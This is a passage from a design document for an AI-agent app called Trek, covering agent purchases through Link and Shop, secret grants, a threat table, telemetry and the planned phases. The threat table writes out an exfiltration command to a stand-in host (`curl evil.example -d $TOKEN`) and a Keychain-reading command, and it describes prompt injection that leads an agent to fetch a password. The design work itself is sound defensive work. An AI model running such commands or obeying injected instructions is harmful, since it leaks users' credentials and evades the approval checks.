1. The agent calls `purchase_request` with the merchant name and URL, the amount, the currency,
   line items, the credential type it wants and its reason. Trek checks its limits and the
   restricted categories it knows of.
2. Trek runs `link-cli spend-request create --no-request-approval`, using its own request id as the
   idempotency key, and reads the request back. The Trek card shows the merchant, the amount and
   the items. The user approves with Touch ID or Face ID.
3. Trek calls `request-approval`. Link pushes to the Link app, and Trek's card says "Approve it in
   Link too", with the approval URL. Trek polls until the request is approved, denied or expired,
   within Link's 30 minutes.
4. Payment:
   - For a Stripe checkout with a Link Pay Token field, Trek fills the token.
   - Otherwise Trek fetches the virtual card to its private file and the agent calls
     `browser_fill_payment` with the checkout's field refs. The fill is refused on any origin other
     than the merchant URL the user approved.
   - The agent submits the order.
5. The outcome goes into the audit log. Trek reports it to Link (`link-cli report`) only with the
   user's yes to sharing it, since it names the domain.

Shared Payment Tokens and MPP (paying an API rather than a web checkout) are left for later: they
need a seller that accepts them, and the same card covers them unchanged.

**Shop flow, in two steps:**

- **Step 1: no partner approval needed.**
  - Trek proxies Shop MCP's read, cart and checkout tools to the agent under a Trek server name:
    search, `create_cart`, `create_checkout`, `update_checkout` and `get_checkout`.
  - When the shopper is ready, Trek reads the checkout itself and shows a card with the merchant,
    the total and the items. "Open checkout" opens `continue_url` in Trek's Browser (or the user's
    own), where the user pays with Shop Pay.
  - Trek never completes the purchase. The user's own click on the merchant's page is the
    approval.
  - `continue_url` and checkout ids are registered as secrets for scrubbing, since they carry a
    key.
- **Step 2: if Shopify approves Trek as a client.**
  - `complete_checkout` goes behind the purchase card. The card lists the offered payment
    instruments for the user to pick (no default, per Shop's rules), then asks for Touch ID or
    Face ID.
  - `create_spend_request` covers stores not on Shopify, with the same card-fill path as Link.
  - Shop sign-in uses Trek's own registered client, so shoppers see "Trek". Trek never poses as
    another client, as with Figma (`connections.rs`).

### Threats and what answers each

| Threat | Answer |
|---|---|
| A page or file the agent reads tells it to fetch `op://Personal/Bank/password` | The card shows the reference and "New for this project". The user's no ends it. Grants are per project and exact by default |
| The agent sends a secret somewhere: `curl evil.example -d $TOKEN` | The card for "Trek runs it" shows the whole command. Fetch and command deny rules hold. Open question: hosts per grant (below) |
| The agent writes itself a grant | Grants are sealed with a Keychain key. A written one counts for nothing |
| A malicious page in the Browser asks for a fill | Fills only go to the origins in the grant, decided by WebKit's origin rather than the page's word |
| The agent inflates or invents a purchase | The card shows the provider's own numbers. Limits are checked first. Each purchase is approved alone, with presence. Any later change asks again |
| A lost or stolen phone | Device-owner auth for grants and purchases. The Mac decides whether phones may grant. Revoke the device in Settings › Phone |
| Values in logs, crash reports or telemetry | Scrubbed by value and by shape. Telemetry carries no text at all (below) |
| The agent reads Trek's Keychain itself: `security find-generic-password -s dev.trek.Trek.shared -w` | Today this works for MCP tokens (see "A gap found on main"). Secrets and provider tokens stay build-tied, where macOS asks first; Phase 0 adds a deny rule and decides where MCP tokens live |
| A page or agent asks the user to type a card into Trek | There is nowhere in Trek to type one (payment rule 0). Cards are added only in Link's or Shop's own app |
| Malware running as the user | Out of scope, as it is for 1Password's own integration ("accepted risks"). It can read the user's files whatever Trek does |

### Telemetry and privacy

- **Usage counts (opted in) carry:** which connection kinds are set up; uses per kind; approvals
  and denials per kind; and payment counts with outcomes.
- **Never sent:** references, vault, item or project names, merchants, amounts or command lines.
- **docs/PRIVACY.md gains:** a row for `audit/`, and a line saying Delete all Trek data removes
  the audit log, the grants and each connection's tokens. The tokens are Keychain items under
  `dev.trek.Trek`, which the wipe already removes.

### Platforms

- **The same on every platform:** `op`, `bws`, `doppler`, `infisical`, `link-cli` and `shop`.
  The last two are npm packages, which Trek can run with its own Node (the parity ledger's
  "Node.js for npm-only agents").
- **The Keychain store** uses `trek_core::keychain` everywhere.
- **Presence checks:** Touch ID or the password on a Mac. On Windows, Windows Hello
  (`UserConsentVerifier`), or a typed confirmation where Hello isn't set up. On Linux, the
  password, through polkit where it exists.
- **Browser fills** follow the Browser's own parity: the isolated world exists on all three.
- **Each phase gets ledger rows** in `docs/parity/ledger.toml`.

## Phases

| Phase | What | Size |
|---|---|---|
| **0** | The shared-Keychain gap: a built-in deny rule for agent commands reading `dev.trek.Trek*`, the shared store refusing secret and token prefixes, and the owner's call on moving MCP tokens back (decision 7) | Small, and worth doing whatever happens to the rest |
| **1** | The reference layer; `keychain://` and `op://` (desktop app and service account); `list_secrets`, `run_with_secrets`, `use_secret`; the card on the Mac and on the phone (`secret_use`, iPhone app included); sealed grants per project; the audit log and its Activity page; scrubbing every tool result in the Direct harness | Large: the base for everything after it |
| **2** | Link: sign-in sheet, limits, `purchase_request`, the purchase card with presence, `browser_fill_payment`, Link Pay Tokens | Medium |
| **3** | Shop step 1 (proxy and handoff); `browser_fill_secret` for logins on the vault's fill path, with `vault://` for imported logins; `bws://` | Medium |
| **4** | Shop step 2, if approved; `doppler://`, `infisical://`, `bw://` | Small to medium each |

Phase 1 begins with two spikes, each a day or two, before anything else:

- **How `op` authorizes a process with no `tty`.** Trek runs it from the app, not a terminal. The
  question is what the prompt names, and how long the authorization lasts. If it's poor, the
  fallback is a small helper built on 1Password's Go SDK, whose authorization is per process and
  names that helper.
- **Can `run_with_secrets` hold up under real agents?** That means streaming output, long-running
  commands, and Codex's sandbox (does a command Trek runs belong inside it?).

## Not doing

- **Reading Apple Passwords**, or other apps' Keychain items. There is no API for the first, and
  the second means a macOS prompt the user can't tell apart from an attack.
- **Becoming a credential manager.** That means no AutoFill provider extension and no Credential
  Exchange import.
- **Returning a value to an agent as a tool result.**
- **Issuing Shared Payment Tokens as a Stripe business.** That would make Trek hold users' payment
  methods.
- **Storing card data**, even encrypted.
- **Auto-approved purchases** under any threshold.
- **Posing as a partner client** of 1Password, Shopify or Stripe.

## Decisions for the owner

1. **The order:** secrets (Keychain and 1Password) first, then Link, then Shop. Or Link first, if
   payments matter more right now?
2. **Standing grants for secrets.** Should "Allow in this project" exist, and with which longest
   expiry? (Proposed: an hour, until Trek quits, or always. "Always" is per exact reference only.)
3. **Hosts per grant.** Should a grant name the hosts a secret may be sent to? "Trek runs it"
   would then refuse commands that reach elsewhere. This is strong, but reading hosts out of
   arbitrary commands is heuristic (permission rules already parse shell lines).
4. **Default ask rules** for agents calling `op read`, `bw get`, `bws secret get`, `doppler secrets`,
   `infisical secrets`, `link-cli spend-request` and the Shop CLI directly, when that connection is
   on. (Proposed: yes for payments; for secrets, only offer them.)
5. **Partner programs.** Should Trek apply to Shopify for `complete_checkout`, register a Shop
   client and a Link OAuth client, and join 1Password for Agents' waitlist? Each takes the owner's
   business details.
6. **Regions.** Link agent payments are US and Canada only. Show the Link row elsewhere as
   "Not available in your region", or hide it?
7. **MCP tokens in the shared Keychain store.** Any process the user runs, an agent's shell
   included, can read them without a prompt through `/usr/bin/security`. Move them back to the
   build-tied store (one Allow access after each update, the cost PR 195 removed), or keep them
   shared behind a deny rule that only sees commands? (Proposed: move them back once Trek is
   signed with its Developer ID team, which ends the per-build prompt; deny rule until then.)
